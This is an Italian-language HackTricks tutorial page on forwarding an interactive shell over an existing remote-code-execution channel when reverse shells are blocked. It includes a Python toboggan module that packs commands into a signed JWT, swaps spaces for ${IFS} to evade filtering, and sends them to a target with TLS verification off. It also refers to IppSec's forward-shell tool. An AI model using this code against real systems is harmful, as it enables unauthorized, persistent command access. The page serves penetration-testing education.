# <span class="translation-source-anchor" id="forward-shells-over-an-existing-rce-channel"></span>Inoltrare shell tramite un canale RCE esistente

{{#include ../banners/hacktricks-training.md}}


Quando è disponibile una RCE, ma una shell inversa viene bloccata da un firewall, NAT o filtro del traffico in uscita, una shell forward tramite il canale RCE può fornire una sessione semi-interattiva.<sup>[[1]](#references)</sup>

Uno strumento consigliato a questo scopo è [toboggan](https://github.com/n3rada/toboggan.git), che racchiude una primitiva di esecuzione dei comandi in una sessione interattiva.<sup>[[1]](#references)</sup>

Per usare toboggan, crea un modulo Python adatto al contesto RCE del sistema di destinazione; l'interfaccia del modulo prevede una funzione `execute(command, timeout)` che restituisce l'output del comando.<sup>[[1]](#references)</sup> Ad esempio, un modulo chiamato `nix.py` potrebbe essere strutturato così:

```python3
import jwt
import httpx

def execute(command: str, timeout: float = None) -> str:
    # Generate JWT Token embedding the command, using space-to-${IFS} substitution for command execution
    token = jwt.encode(
        {"cmd": command.replace(" ", "${IFS}")}, "!rLsQaHs#*&L7%F24zEUnWZ8AeMu7^", algorithm="HS256"
    )

    response = httpx.get(
        url="https://vulnerable.io:3200",
        headers={"Authorization": f"Bearer {token}"},
        timeout=timeout,
        # ||BURP||
        verify=False,
    )

    # Check if the request was successful
    response.raise_for_status()

    return response.text
```

Esegui il modulo con la sintassi attuale della riga di comando di toboggan:<sup>[[1]](#references)</sup>

```shell
toboggan nix.py
```

In questo modo si avvia la sessione interattiva. Per il backend integrato di Burp Suite, usa `toboggan --request burp_request.xml`; per un backend basato su un wrapper di comandi, usa `toboggan --exec-wrapper '<command_template>'`.<sup>[[1]](#references)</sup>

Un'altra possibilità è l'implementazione di shell forward `IppSec` [**https://github.com/IppSec/forward-shell**](https://github.com/IppSec/forward-shell).<sup>[[2]](#references)</sup>

Devi modificare le seguenti parti:<sup>[[2]](#references)</sup>

- L’URL dell’host vulnerabile
- Il prefisso e il suffisso del payload (se presenti)
- Il modo in cui viene inviato il payload (intestazioni? dati? informazioni aggiuntive?)

Quindi puoi **inviare comandi** oppure usare il comando **`upgrade`** per ottenere una PTY completa; l'implementazione interroga l'output a intervalli di circa 1,3 secondi.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [toboggan](https://github.com/n3rada/toboggan)
- [2] [shell inversa](https://github.com/IppSec/forward-shell)

{{#include ../banners/hacktricks-training.md}}
